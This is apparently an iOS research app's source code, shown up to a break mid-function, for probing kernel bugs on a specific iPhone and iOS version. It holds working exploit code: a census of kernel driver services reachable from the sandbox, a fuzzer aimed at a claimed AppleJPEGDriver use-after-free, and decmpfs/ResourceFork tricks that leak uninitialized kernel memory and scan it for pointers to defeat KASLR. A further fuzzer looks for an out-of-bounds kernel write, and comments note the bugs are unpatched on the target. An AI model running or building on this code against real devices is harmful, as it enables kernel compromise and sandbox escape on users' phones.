// AVETest - standalone minimal app for CVE-2026-64747 (AppleAVE2) recon.
// Self-contained copy of the ave_recon fuzz from OurSword.m; no libjailbreak.
#import <UIKit/UIKit.h>
#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurfaceRef.h>
#include <unistd.h>
#include <mach/mach.h>
#include <mach/mach_host.h>
#include <sys/utsname.h>
#include <sys/stat.h>
#include <sys/sysctl.h>
#include <fcntl.h>
#include <pthread.h>
#include <stdint.h>
#include <stdbool.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <signal.h>
#include <sys/mman.h>
#include <sys/xattr.h>
#include <sys/mount.h>
#include <setjmp.h>
#include <stdarg.h>
#import <VideoToolbox/VideoToolbox.h>
#import <CoreMedia/CoreMedia.h>
#import <CoreVideo/CoreVideo.h>

static FILE *g_oursword_log = NULL;
static UITextView *gLogView = nil;

static NSMutableString *gLogBuf = nil;
static BOOL gLogUpdatePending = NO;

static void log_line(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static void log_line(const char *fmt, ...)
{
    char buf[2048];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    fprintf(stderr, "%s", buf);
    if (g_oursword_log) {
        fputs(buf, g_oursword_log);
        fflush(g_oursword_log);
    }
    if (gLogView) {
        NSString *s = [NSString stringWithUTF8String:buf];
        if (s) {
            @synchronized(gLogView) {
                if (!gLogBuf) gLogBuf = [NSMutableString string];
                [gLogBuf appendString:s];
                // cap buffer: keep last ~256KB
                if (gLogBuf.length > 256 * 1024)
                    [gLogBuf deleteCharactersInRange:
                        NSMakeRange(0, gLogBuf.length - 256 * 1024)];
            }
            // coalesce: at most ONE pending UI update on main queue.
            // previously every printf queued a block doing O(n) string
            // append -> main thread drowned during fuzz phases -> frozen UI.
            if (!gLogUpdatePending) {
                gLogUpdatePending = YES;
                dispatch_async(dispatch_get_main_queue(), ^{
                    gLogUpdatePending = NO;
                    UITextView *tv = gLogView;
                    if (!tv) return;
                    NSString *tail;
                    @synchronized(gLogView) {
                        NSUInteger n = gLogBuf.length;
                        NSUInteger keep = n > 32768 ? 32768 : n;
                        tail = [gLogBuf substringWithRange:
                                NSMakeRange(n - keep, keep)];
                    }
                    tv.text = tail;
                    // autoscroll to bottom
                    if (tv.text.length)
                        [tv scrollRangeToVisible:NSMakeRange(tv.text.length - 1, 1)];
                });
            }
        }
    }
}
#define printf(...) log_line(__VA_ARGS__)

// ===== brief summary view: phase markers + key results only =====
static UITextView *gSumView = nil;
static NSMutableString *gSumBuf = nil;
static BOOL gSumUpdatePending = NO;

static void sum_line(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static void sum_line(const char *fmt, ...)
{
    char buf[512];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    NSString *s = [NSString stringWithUTF8String:buf];
    if (!s) return;
    @synchronized(gSumBuf) {
        if (!gSumBuf) gSumBuf = [NSMutableString string];
        [gSumBuf appendString:s];
        [gSumBuf appendString:@"\n"];
        if (gSumBuf.length > 16384)
            [gSumBuf deleteCharactersInRange:
                NSMakeRange(0, gSumBuf.length - 16384)];
    }
    if (gSumView && !gSumUpdatePending) {
        gSumUpdatePending = YES;
        dispatch_async(dispatch_get_main_queue(), ^{
            gSumUpdatePending = NO;
            UITextView *tv = gSumView;
            if (!tv) return;
            NSString *tail;
            @synchronized(gSumBuf) { tail = [gSumBuf copy]; }
            tv.text = tail;
            if (tv.text.length)
                [tv scrollRangeToVisible:NSMakeRange(tv.text.length - 1, 1)];
        });
    }
}

static void oursword_open_log(void)
{
    if (g_oursword_log) return;
    NSString *docs = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
    [[NSFileManager defaultManager] createDirectoryAtPath:docs
                              withIntermediateDirectories:YES attributes:nil error:nil];
    NSString *path = [docs stringByAppendingPathComponent:@"oursword_log.txt"];
    g_oursword_log = fopen(path.fileSystemRepresentation, "a");
    if (g_oursword_log) setvbuf(g_oursword_log, NULL, _IONBF, 0);
    printf("[i] log file: %s (fp=%p)\n", path.fileSystemRepresentation, g_oursword_log);
}

static sigjmp_buf g_oursword_jb;
static volatile sig_atomic_t g_oursword_jb_armed = 0;
static pthread_t g_oursword_jb_thread = 0;
static const char *g_oursword_stage = "init";

static void oursword_crash_handler(int sig)
{
    const char *msg = "\n[i] !!! CRASH signal ";
    if (g_oursword_log) {
        write(fileno(g_oursword_log), msg, strlen(msg));
        char b[8]; int n = snprintf(b, sizeof(b), "%d", sig);
        write(fileno(g_oursword_log), b, n);
        write(fileno(g_oursword_log), " at stage=", 12);
        write(fileno(g_oursword_log), g_oursword_stage, strlen(g_oursword_stage));
        write(fileno(g_oursword_log), "\n", 1);
        fsync(fileno(g_oursword_log));
    }
    if (g_oursword_jb_armed && pthread_equal(pthread_self(), g_oursword_jb_thread)) {
        g_oursword_jb_armed = 0;
        siglongjmp(g_oursword_jb, sig);
    }
    signal(sig, SIG_DFL);
    raise(sig);
}
static void oursword_install_crash_handlers(void)
{
    signal(SIGSEGV, oursword_crash_handler);
    signal(SIGBUS, oursword_crash_handler);
    signal(SIGABRT, oursword_crash_handler);
    signal(SIGILL, oursword_crash_handler);
    signal(SIGTRAP, oursword_crash_handler);
    signal(SIGFPE, oursword_crash_handler);
}

static BOOL qword_is_kptr(uint64_t v)
{
    return (v >= 0xfffffff000000000ULL && v < 0xffffffff00000000ULL) ||
           (v >= 0xfffffe0000000000ULL && v < 0xfffffe8000000000ULL);
}

typedef struct __attribute__((packed)) {
    uint32_t sourceID;
    uint32_t field_04;
    uint32_t destID;
    uint32_t field_0C;
    uint32_t field_10;
    uint32_t width;
    uint32_t height;
    uint32_t field_1C;
    uint8_t  flags;
    uint8_t  pad_21[3];
    uint32_t xOffset;
    uint32_t yOffset;
    uint32_t subsampling;
    uint64_t asyncToken;
    uint64_t asyncToken2;
    uint64_t field_40;
    uint32_t codecID;
    uint32_t outWidth;
    uint32_t outHeight;
    uint32_t field_54;
} AJPEGStruct;

static volatile int g_jpeg_stop = 0;

static io_service_t jpeg_find_service(void)
{
    io_iterator_t iter = 0;
    if (IOServiceGetMatchingServices(kIOMainPortDefault,
            IOServiceMatching("AppleJPEGDriver"), &iter) != KERN_SUCCESS || !iter)
        return 0;
    io_service_t svc = IOIteratorNext(iter);
    IOObjectRelease(iter);
    return svc;
}

static NSData *jpeg_make_data(uint32_t w, uint32_t h)
{
    UIGraphicsBeginImageContext(CGSizeMake(w, h));
    [[UIColor redColor] setFill];
    UIRectFill(CGRectMake(0, 0, w, h));
    [[UIColor blueColor] setFill];
    UIRectFill(CGRectMake(0, 0, w / 2, h / 2));
    UIImage *img = UIGraphicsGetImageFromCurrentImageContext();
    UIGraphicsEndImageContext();
    return UIImageJPEGRepresentation(img, 0.9);
}

static IOSurfaceRef jpeg_src_surface(NSData *jpegData)
{
    size_t len = jpegData.length;
    size_t allocLen = (len + 0x3FFF) & ~0x3FFFUL;
    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @(allocLen),
        (id)kIOSurfaceHeight: @1,
        (id)kIOSurfaceBytesPerElement: @1,
        (id)kIOSurfacePixelFormat: @0x20202020,
    };
    IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    if (!surf) return NULL;
    IOSurfaceLock(surf, 0, NULL);
    memcpy(IOSurfaceGetBaseAddress(surf), jpegData.bytes, jpegData.length);
    IOSurfaceUnlock(surf, 0, NULL);
    return surf;
}

static IOSurfaceRef jpeg_dst_surface(uint32_t w, uint32_t h)
{
    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @(w),
        (id)kIOSurfaceHeight: @(h),
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @0x42475241,
    };
    return IOSurfaceCreate((__bridge CFDictionaryRef)props);
}

static void jpeg_fill(AJPEGStruct *in, uint32_t srcID, uint32_t dstID,
                      uint32_t w, uint32_t h, uint8_t flags, uint64_t token, uint32_t codecID)
{
    memset(in, 0, sizeof(*in));
    in->sourceID = srcID;
    in->field_04 = w * h;
    in->destID = dstID;
    in->field_0C = w * h * 4;
    in->width = w;
    in->height = h;
    in->outWidth = w;
    in->outHeight = h;
    in->subsampling = 3;
    in->flags = flags;
    in->asyncToken = token;
    in->codecID = codecID;
}

// ===== CVE-2026-43816 AppleJPEGDriver UAF fuzz =====
// Fixed ONLY in iOS 26.6; absent from all 18.7.x advisories; kext code
// verified identical 18.7.8->18.7.12 => alive on XS 18.7.8.
// Reporter demonstrated 64-bit kernel register control from an
// unprivileged app (Lockdown Mode OK). No public PoC.
// Strategy: map selector surface, then fuzz decode ABI — struct field
// extremes, geometry/buffer-size mismatches, dst pixel formats,
// malformed JPEG payloads, async+close churn.
// Every case prints params BEFORE the call: panic log names the culprit.

static kern_return_t jfz_call(io_connect_t c, uint32_t sel, const void *in,
                              size_t inSize, void *out, size_t *outSize)
{
    return IOConnectCallStructMethod(c, sel, in, inSize, out, outSize);
}

static void jfz_case(io_connect_t c, uint32_t sel, AJPEGStruct *in,
                     const char *tag)
{
    AJPEGStruct out = {0};
    size_t osz = sizeof(out);
    printf("[i] 43816: %s sel=%u src=%u dst=%u f04=%#x f0c=%#x f10=%#x "
           "f1c=%#x w=%u h=%u fl=%#x xo=%u yo=%u sub=%u tok=%#llx/%#llx "
           "f40=%#llx cd=%u ow=%u oh=%u f54=%#x\n",
           tag, sel, in->sourceID, in->destID, in->field_04, in->field_0C,
           in->field_10, in->field_1C, in->width, in->height, in->flags,
           in->xOffset, in->yOffset, in->subsampling,
           (unsigned long long)in->asyncToken,
           (unsigned long long)in->asyncToken2,
           (unsigned long long)in->field_40, in->codecID,
           in->outWidth, in->outHeight, in->field_54);
    fflush(stdout);
    // sync decode (asyncToken==0) hangs forever in AppleJPEGDriver on
    // XS/18.7.8 - completion never arrives without camera pipeline.
    // Force async so every case exercises parse/queue then returns.
    AJPEGStruct tin = *in;
    static unsigned tokctr = 0;
    if (!tin.asyncToken && !tin.asyncToken2)
        tin.asyncToken = 0xF000 + (++tokctr & 0xFFF);
    kern_return_t kr = jfz_call(c, sel, &tin, sizeof(tin), &out, &osz);
    printf("[i] 43816: %s kr=%#x\n", tag, kr);
    sum_line("jpeg %s -> %#x", tag, kr); // live feed: shows alive vs wedged
    fflush(stdout);
    usleep(3000); // pace async submits - never-completing queue wedges fast
}

static IOSurfaceRef jfz_dst_fmt(uint32_t w, uint32_t h, uint32_t fmt, uint32_t bpe)
{
    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @(w),
        (id)kIOSurfaceHeight: @(h),
        (id)kIOSurfaceBytesPerElement: @(bpe),
        (id)kIOSurfacePixelFormat: @(fmt),
    };
    return IOSurfaceCreate((__bridge CFDictionaryRef)props);
}

// ===== IOKit service open census =====
// Maps which kernel attack surfaces are reachable from the app sandbox on
// XS/18.7.8 — needed to prioritize the 27.2-advisory CVEs (none backported).
// For each class: instance count + IOServiceOpen kr for types 0..7.
static void svc_open_census(void)
{
    static const char *svcs[] = {
        // media/codec drivers (43816, 64747, 65407, 112689, 112705...)
        "AppleJPEGDriver", "AppleAVE2Driver", "AppleAVE2", "AppleAVD",
        "AppleH11ANEInterface", "H11ANEIn", "AppleM2ScalerCSCDriver",
        // surfaces/framebuffer (112477 race, 112459 race, 64760 leak)
        "IOSurfaceRoot", "IOSurface", "IOMobileFramebuffer",
        // storage (112554 OOB read)
        "IOBlockStorageDriver", "IOFlashStorage", "AppleARMStorage",
        "IOMedia", "IOMobileStorage", "AppleEffaceableStorage",
        "AppleAPFSContainer", "AppleAPFS",
        // compression (113910 kernel mem disclose)
        "AppleCompression", "AppleCompressedSwift",
        // HID (112515 OOB read -> kernel mem)
        "IOHIDEventService", "IOHIDSystem", "IOHIDDevice",
        // wifi/skywalk (28819 packet_copy, Skywalk mem disclose)
        "IOSkywalkFamily", "IO80211Family", "AppleBCMWLAN",
        "IOSkywalkPacketPool", "IOSkywalkInterface",
        // gpu (64691 GPU buffer overflow, IOGPUFamily diff)
        "AGXAccelerator", "IOGPU", "IOGPUDevice",
        // SEP/crypto (20637 SEPKeyStore UAF)
        "AppleSEPManager", "AppleSEPKeyStore", "AppleKeyStore",
        "AppleS8000AES", "AppleSPU",
        // audio (86969 CoreAudio OOB write -> kernel)
        "IOAudioEngine", "AppleAudioDMA", "AppleUSBAudio",
        // misc kernel surfaces
        "IOPMrootDomain", "IOResources", "IOTimeSync",
        "AppleDialogSPMIPMUN", "AppleSMC", "AppleCharger",
        "IOAccessoryManager", "AppleMultiTouchSPI",
        "AppleT8015USBXDCI", "IOUSBHostDevice", "ApplePCIE",
    };
    int n = sizeof(svcs) / sizeof(svcs[0]);
    printf("[i] census: scanning %d service classes\n", n);
    for (int i = 0; i < n; i++) {
        io_iterator_t it = 0;
        kern_return_t mkr = IOServiceGetMatchingServices(kIOMainPortDefault,
            IOServiceMatching(svcs[i]), &it);
        if (mkr != KERN_SUCCESS || !it) {
            printf("[i] census %-28s match kr=%#x\n", svcs[i], mkr);
            continue;
        }
        int cnt = 0;
        io_service_t s;
        while ((s = IOIteratorNext(it)) != IO_OBJECT_NULL) {
            cnt++;
            if (cnt <= 2) { // open-probe first 2 instances only
                for (uint32_t t = 0; t < 8; t++) {
                    io_connect_t conn = MACH_PORT_NULL;
                    kern_return_t okr = IOServiceOpen(s, mach_task_self(), t, &conn);
                    if (okr == KERN_SUCCESS && conn) {
                        printf("[i] census %-28s #%d type%u OPEN\n", svcs[i], cnt, t);
                        IOServiceClose(conn);
                    } else if (t == 0 || okr != 0xe00002c7 /*kIOReturnUnsupported*/) {
                        printf("[i] census %-28s #%d type%u kr=%#x\n", svcs[i], cnt, t, okr);
                    }
                }
            }
            IOObjectRelease(s);
        }
        IOObjectRelease(it);
        printf("[i] census %-28s instances=%d\n", svcs[i], cnt);
        fflush(stdout);
    }
    printf("[i] census: done\n");
}

// ===== CVE-2026-113910 LZBITMAP self-copy kernel memory disclosure =====
// AppleFSCompressionTypeZlib fast-path SIMD copies from uninitialized
// buffer when period < 8 (period=0 leaks full 64kB pages verbatim).
// Fixed only in iOS 27.2/26.7.2 — kext code verified identical on
// 18.7.8->18.7.12 => ALIVE on XS. PoC by Tucker Willenborg.
// Reachability on iOS sandbox unknown: setxattr(com.apple.decmpfs) +
// chflags(UF_COMPRESSED) + mmap may be denied — log every errno.
static void put24lzb(uint8_t *d, uint32_t v)
{
    d[0] = v & 0xff; d[1] = (v >> 8) & 0xff; d[2] = (v >> 16) & 0xff;
}
static void lzb_chunk(uint8_t *c)
{
    put24lzb(c + 0, 172);
    put24lzb(c + 3, 32768);
    put24lzb(c + 6, 15);
    put24lzb(c + 9, 16);
    put24lzb(c + 12, 17);
    memset(c + 17, 0xff, 138);
    c[17] = 0x31;
    c[154] = 0xbf;
}
static void decmpfs_leak(void)
{
    printf("[i] 113910: LZBITMAP decmpfs leak probe start\n");
    NSString *dir = NSTemporaryDirectory();
    NSString *path = [dir stringByAppendingPathComponent:@"lzb.bin"];
    const char *cpath = path.UTF8String;

    uint8_t hdr[370] = { 'f','p','m','c', 13,0,0,0, 0,0,1,0,0,0,0,0,
                         'Z','B','M',9 };
    lzb_chunk(hdr + 20);
    lzb_chunk(hdr + 192);
    put24lzb(hdr + 364, 6);

    int fd = open(cpath, O_CREAT | O_TRUNC | O_RDWR, 0644);
    if (fd < 0) { printf("[i] 113910: open errno=%d\n", errno); return; }
    close(fd);
    int xr = setxattr(cpath, "com.apple.decmpfs", hdr, sizeof(hdr), 0, XATTR_NOFOLLOW);
    printf("[i] 113910: setxattr decmpfs kr=%d errno=%d\n", xr, errno);
    int cr = chflags(cpath, 0x20 /*UF_COMPRESSED*/);
    printf("[i] 113910: chflags UF_COMPRESSED kr=%d errno=%d\n", cr, errno);

    int mfd = open(cpath, O_RDONLY);
    if (mfd < 0) { printf("[i] 113910: reopen errno=%d\n", errno); return; }
    const size_t SIZE = 65536;
    const int LOOPS = 32; // 2MB of leaked kernel pages
    uint8_t *m = mmap(NULL, SIZE, PROT_READ, MAP_SHARED, mfd, 0);
    if (m == MAP_FAILED) {
        printf("[i] 113910: mmap errno=%d\n", errno);
        close(mfd); return;
    }
    // first loop: is the mapping even decoding? print head bytes
    volatile uint8_t probe = m[0];
    printf("[i] 113910: mmap ok m[0]=%#x, scanning %d loops...\n", probe, LOOPS);
    int kptrs = 0, nonzero = 0, ptrs[64]; int nptr = 0;
    uint64_t seen[256]; int nseen = 0;
    for (int i = 0; i < LOOPS; i++) {
        for (size_t off = 0; off + 8 <= SIZE; off += 8) {
            uint64_t v; memcpy(&v, m + off, 8);
            if (v) nonzero++;
            if (qword_is_kptr(v)) {
                kptrs++;
                if (nseen < 256) {
                    int dup = 0;
                    for (int k = 0; k < nseen; k++) if (seen[k] == v) { dup = 1; break; }
                    if (!dup) {
                        seen[nseen++] = v;
                        if (nptr < 64) ptrs[nptr++] = (int)(off & 0xffff);
                    }
                }
            }
        }
        msync(m, SIZE, MS_INVALIDATE);
    }
    printf("[i] 113910: leak scan done nonzero=%d kptrs=%d unique=%d\n",
           nonzero, kptrs, nseen);
    // print up to 32 unique kernel pointers (KASLR slide candidates)
    for (int i = 0; i < nseen && i < 32; i++)
        printf("[i] 113910: kptr[%d] = 0x%llx\n", i,
               (unsigned long long)seen[i]);
    // hexdump first 128 bytes of last decode for sanity
    printf("[i] 113910: head:");
    for (int i = 0; i < 128; i++) printf("%02x", m[i]);
    printf("\n[i] 113910: tail:");
    for (int i = SIZE - 64; i < SIZE; i++) printf("%02x", m[i]);
    printf("\n");
    munmap(m, SIZE);
    close(mfd);
    unlink(cpath);
    printf("[i] 113910: leak probe done\n");
}

// ===== CVE-2026-???? "Bytes from the Abyss" — decmpfs bytes_read underflow =====
// Tucker Willenborg: decmpfs_fetch_uncompressed_data -> type->fetch returns
// bytes_read = decoded - skip; skip (offset&0xffff) can exceed decoded bytes
// => u64 underflow => did_read huge => tail-zero memset skipped => page
// committed UNINITIALIZED = kernel heap disclosure via mmap.
// Fixed only in 26.6.1/15.8.2 — never backported to 18.7.x => ALIVE on XS.
// Type 10 (Stored) + com.apple.ResourceFork 1-3 byte chunks leak 3 pages
// (48kB) of kernel memory per 64kB chunk, ~2GB/s. Sandbox reachability:
// same setxattr/chflags path as LZBITMAP probe.
static int decmpfs_mkfile(const char *cpath, int type, uint64_t usize,
                          const void *rsrc, size_t rsrclen, const void *inl, size_t inllen)
{
    uint8_t hdr[16 + 3786];
    memset(hdr, 0, sizeof(hdr));
    hdr[0]='f'; hdr[1]='p'; hdr[2]='m'; hdr[3]='c';
    hdr[4]=type; hdr[5]=hdr[6]=hdr[7]=0;
    memcpy(hdr + 8, &usize, 8);
    if (inllen) memcpy(hdr + 16, inl, inllen);

    int fd = open(cpath, O_CREAT | O_TRUNC | O_RDWR, 0644);
    if (fd < 0) return -1;
    close(fd);
    int xr = setxattr(cpath, "com.apple.decmpfs", hdr, 16 + (inllen > 3786 ? 3786 : inllen), 0, XATTR_NOFOLLOW);
    if (xr != 0) return xr;
    if (rsrc && rsrclen) {
        xr = setxattr(cpath, "com.apple.ResourceFork", rsrc, rsrclen, 0, XATTR_NOFOLLOW);
        if (xr != 0) return 1000 + xr;
    }
    return chflags(cpath, 0x20);
}

static void decmpfs_scan_leak(const char *tag, uint8_t *m, size_t size,
                              size_t stride, size_t loff, size_t hioff)
{
    // scan [loff,hioff) of every stride-byte region for kernel pointers
    uint64_t seen[512]; int nseen = 0;
    int nonzero = 0;
    size_t regions = size / stride;
    for (size_t r = 0; r < regions; r++) {
        uint8_t *base = m + r * stride;
        for (size_t off = loff; off + 8 <= hioff; off += 8) {
            uint64_t v; memcpy(&v, base + off, 8);
            if (!v) continue;
            nonzero++;
            if (qword_is_kptr(v) && nseen < 512) {
                int dup = 0;
                for (int k = 0; k < nseen; k++) if (seen[k] == v) { dup = 1; break; }
                if (!dup) seen[nseen++] = v;
            }
        }
    }
    printf("[i] %s: scanned %zu regions nonzero=%d uniq_kptrs=%d\n",
           tag, regions, nonzero, nseen);
    for (int i = 0; i < nseen && i < 24; i++)
        printf("[i] %s: kptr[%d] = 0x%llx\n", tag, i, (unsigned long long)seen[i]);
    sum_line("%s: nonzero=%d uniq_kptrs=%d", tag, nonzero, nseen);
    fflush(stdout);
}

static void decmpfs_abyss(void)
{
    printf("[i] abyss: Stored type-10 decmpfs underflow leak probe\n");
    NSString *dir = NSTemporaryDirectory();
    NSString *path = [dir stringByAppendingPathComponent:@"abyss.bin"];
    const char *cpath = path.UTF8String;

    // CHUNKS 1-byte-ish stored chunks; each 64kB chunk leaks pages 1-3
    // NOTE: 32 chunks (2MB mmap) black-screened the app - reverted to 8
    const int CHUNKS = 8;
    const size_t CHUNK = 65536, SIZE = (size_t)CHUNKS * CHUNK;
    uint32_t table = (CHUNKS + 1) * 4;
    uint8_t rsrc[4096]; memset(rsrc, 0, sizeof(rsrc));
    memcpy(rsrc, &table, 4);
    size_t roff = table;
    for (int i = 0; i < CHUNKS; i++) {
        uint32_t end = (uint32_t)(roff + 2);
        memcpy(rsrc + 4 + 4 * i, &end, 4);
        rsrc[roff++] = 0xCC; rsrc[roff++] = 'A';
    }
    size_t rlen = roff;

    int mk = decmpfs_mkfile(cpath, 10, SIZE, rsrc, rlen, NULL, 0);
    printf("[i] abyss: mkfile kr=%d\n", mk);
    if (mk != 0) { unlink(cpath); return; }

    int mfd = open(cpath, O_RDONLY);
    if (mfd < 0) { printf("[i] abyss: reopen errno=%d\n", errno); unlink(cpath); return; }
    uint8_t *m = mmap(NULL, SIZE, PROT_READ, MAP_PRIVATE, mfd, 0);
    if (m == MAP_FAILED) {
        printf("[i] abyss: mmap errno=%d\n", errno);
        close(mfd); unlink(cpath); return;
    }
    madvise(m, SIZE, MADV_RANDOM);
    // touch page 1 of each chunk (offset+16384) to trigger the decode+leak
    volatile uint8_t t = 0;
    for (int c = 0; c < CHUNKS; c++)
        for (size_t p = CHUNK / 4; p < CHUNK; p += CHUNK / 4)
            t ^= m[c * CHUNK + p];
    printf("[i] abyss: touched, t=%#x scanning...\n", t);
    decmpfs_scan_leak("abyss", m, SIZE, CHUNK, CHUNK/4, CHUNK);
    munmap(m, SIZE);
    close(mfd);
    unlink(cpath);
    printf("[i] abyss: probe done\n");
}

// ===== decmpfs ResourceFork table write-fuzz =====
// end_offset[] is fully user-controlled (u32 cumulative). If the decoder
// trusts it for write positioning without validation -> OOB kernel write.
// Fuzz table_size / offsets / chunk counts / decmpfs type+usize combos.
// Panic anywhere = primitive found; clean finish = surface is read-only.
// rsrcfz v2: open() validates decmpfs -> garbage tables die with EINVAL
// before reaching the decoder. New strategy: build VALID tables, then
// create *consistency mismatches* that pass open but confuse pagein:
//  - usize implies more 64kB chunks than the table has entries
//    => decoder reads end_offset[] past the table into chunk data
//  - table_size field lies about entry count / data start
//  - duplicate end_offsets (zero-size chunks), truncated last offset
// Histogram of mk/open/mmap/touch outcomes printed at end.
static int g_rsz_mkfail, g_rsz_openfail, g_rsz_mmapfail, g_rsz_touched;

// build resource fork: table_size=(K+1)*4, K ascending end_offsets,
// then `dlen` bytes of chunk payload. Returns blob length.
static size_t rsrc_build(uint8_t *b, size_t cap, uint32_t table_size,
                         const uint32_t *offs, int k, size_t dlen)
{
    memset(b, 0, cap);
    memcpy(b, &table_size, 4);
    for (int i = 0; i < k; i++) memcpy(b + 4 + 4 * i, &offs[i], 4);
    size_t data_at = table_size < cap ? table_size : cap;
    memset(b + data_at, 0x41, dlen < cap - data_at ? dlen : cap - data_at);
    return data_at + dlen < cap ? data_at + dlen : cap;
}

static void decmpfs_rsrc_fuzz(void)
{
    printf("[i] rsrcfz: ResourceFork consistency fuzz v2 start\n");
    NSString *dir = NSTemporaryDirectory();
    NSString *path = [dir stringByAppendingPathComponent:@"rsfz.bin"];
    const char *cpath = path.UTF8String;

    uint8_t rsrc[3800];
    int attempts = 0;
    g_rsz_mkfail = g_rsz_openfail = g_rsz_mmapfail = g_rsz_touched = 0;

    // baseline: K chunks each 2 bytes stored, usize = K*64kB
    // mutation classes applied per (type,K,usize_chunks) combo
    static const int TYPES[] = {10, 12, 14};
    // usize in chunks: table will have fewer/more entries than this
    static const int UCH[] = {4, 8, 16, 64, 256};
    static const int TBL[] = {1, 4, 8, 16};

    for (unsigned t = 0; t < sizeof(TYPES)/sizeof(TYPES[0]); t++) {
        for (unsigned uc = 0; uc < sizeof(UCH)/sizeof(UCH[0]); uc++) {
            for (unsigned tb = 0; tb < sizeof(TBL)/sizeof(TBL[0]); tb++) {
                for (int mut = 0; mut < 6; mut++) {
                    attempts++;
                    int K = TBL[tb];
                    uint32_t table = (K + 1) * 4;
                    uint32_t offs[20];
                    // valid ascending offsets, 2 bytes per chunk
                    uint32_t cur = table;
                    for (int i = 0; i < K; i++) { cur += 2; offs[i] = cur; }
                    // mutation classes
                    switch (mut) {
                    case 1: // table_size lies: claims fewer entries
                        table = (K > 2 ? K - 2 : 1) * 4; break;
                    case 2: // duplicate offsets -> zero-size chunks
                        if (K > 2) { offs[K/2] = offs[K/2 - 1]; } break;
                    case 3: // last offset truncated (chunk larger than data)
                        if (K > 0) offs[K-1] = table + 1; break;
                    case 4: // non-monotonic dip in the middle
                        if (K > 4) offs[K/2] = table; break;
                    case 5: // offset jumps far past blob
                        if (K > 0) offs[K-1] = 0xfffff000; break;
                    }
                    size_t rlen = rsrc_build(rsrc, sizeof(rsrc), table,
                                             offs, K, K * 2 + 64);
                    uint64_t usize = (uint64_t)UCH[uc] * 65536;
                    int mk = decmpfs_mkfile(cpath, TYPES[t], usize,
                                            rsrc, rlen, NULL, 0);
                    if (mk != 0) { g_rsz_mkfail++; continue; }
                    int mfd = open(cpath, O_RDONLY);
                    if (mfd < 0) {
                        g_rsz_openfail++;
                        if (g_rsz_openfail <= 12)
                            printf("[i] rsrcfz OPENFAIL att=%d t=%d uc=%d tb=%d mut=%d errno=%d (%s)\n",
                                   attempts, TYPES[t], UCH[uc], TBL[tb], mut, errno, strerror(errno));
                        unlink(cpath); continue;
                    }
                    size_t msz = usize > (4u<<20) ? (4u<<20) : (size_t)usize;
                    if (msz < 4096) msz = 4096;
                    uint8_t *m = mmap(NULL, msz, PROT_READ, MAP_PRIVATE, mfd, 0);
                    if (m == MAP_FAILED) { g_rsz_mmapfail++; }
                    else {
                        // touch every 64kB chunk's second page -> force decode
                        volatile uint8_t acc = 0;
                        for (size_t off = 16384; off < msz; off += 65536)
                            acc ^= m[off];
                        (void)acc;
                        g_rsz_touched++;
                        munmap(m, msz);
                    }
                    close(mfd);
                    unlink(cpath);
                    if ((attempts & 0x1f) == 0) {
                        printf("[i] rsrcfz att=%d t=%d uc=%d tb=%d mut=%d "
                               "mk=%d op=%d mm=%d ok=%d\n",
                               attempts, TYPES[t], UCH[uc], TBL[tb], mut,
                               g_rsz_mkfail, g_rsz_openfail, g_rsz_mmapfail,
                               g_rsz_touched);
                        fflush(stdout);
                    }
                }
            }
        }
    }
    printf("[i] rsrcfz: done attempts=%d mkfail=%d openfail=%d mmapfail=%d touched=%d\n",
           attempts, g_rsz_mkfail, g_rsz_openfail, g_rsz_mmapfail, g_rsz_touched);
    sum_line("rsrcfz: att=%d mkfail=%d openfail=%d mmapfail=%d touched=%d",
             attempts, g_rsz_mkfail, g_rsz_openfail, g_rsz_mmapfail, g_rsz_touched);
}

// ===== CVE-2026-43816 AppleJPEGDriver UAF fuzz =====
static void jpeg_fuzz43816(void)
{
    printf("[i] 43816: AppleJPEGDriver UAF fuzz start\n");
    io_service_t svc = jpeg_find_service();
    if (!svc) { printf("[i] 43816: service not found\n"); return; }
    io_connect_t c = 0;
    kern_return_t okr = IOServiceOpen(svc, mach_task_self(), 0, &c);
    printf("[i] 43816: open kr=%#x conn=%#x\n", okr, c);
    if (okr != KERN_SUCCESS || !c) { IOObjectRelease(svc); return; }

    // small fast surfaces for fuzzing
    uint32_t FW = 256, FH = 256;
    NSData *fjpeg = jpeg_make_data(FW, FH);
    IOSurfaceRef fsrc = jpeg_src_surface(fjpeg);
    IOSurfaceRef fdst = jpeg_dst_surface(FW, FH);
    uint32_t sID = fsrc ? IOSurfaceGetID(fsrc) : 0;
    uint32_t dID = fdst ? IOSurfaceGetID(fdst) : 0;
    printf("[i] 43816: src=%u dst=%u\n", sID, dID);
    if (!fsrc || !fdst) { IOServiceClose(c); IOObjectRelease(svc); return; }

    AJPEGStruct base;
    jpeg_fill(&base, sID, dID, FW, FH, 0, 0, 0);

    // Phase A: selector map — which selectors accept the 0x58 struct?
    for (uint32_t sel = 0; sel <= 15; sel++) {
        AJPEGStruct in = base; in.asyncToken = 0xA0 + sel;
        AJPEGStruct out = {0}; size_t osz = sizeof(out);
        kern_return_t kr = jfz_call(c, sel, &in, sizeof(in), &out, &osz);
        printf("[i] 43816: selmap sel=%u kr=%#x osz=%lu\n",
               sel, kr, (unsigned long)osz);
        fflush(stdout);
    }
    // struct size variants on sel1
    {
        static const size_t szs[] = {0x40, 0x50, 0x58, 0x60, 0x80, 0x100};
        for (int i = 0; i < 6; i++) {
            AJPEGStruct in = base;
            in.asyncToken = 0xB100 + i; // async - sync decode hangs driver
            char tag[32]; snprintf(tag, sizeof(tag), "size-%#zx", szs[i]);
            AJPEGStruct out = {0}; size_t osz = sizeof(out);
            printf("[i] 43816: %s in=%#zx\n", tag, szs[i]); fflush(stdout);
            kern_return_t kr = jfz_call(c, 1, &in, szs[i], &out, &osz);
            printf("[i] 43816: %s kr=%#x\n", tag, kr); fflush(stdout);
        }
    }

    // baseline sync decode sanity
    jfz_case(c, 1, &base, "baseline-sync");

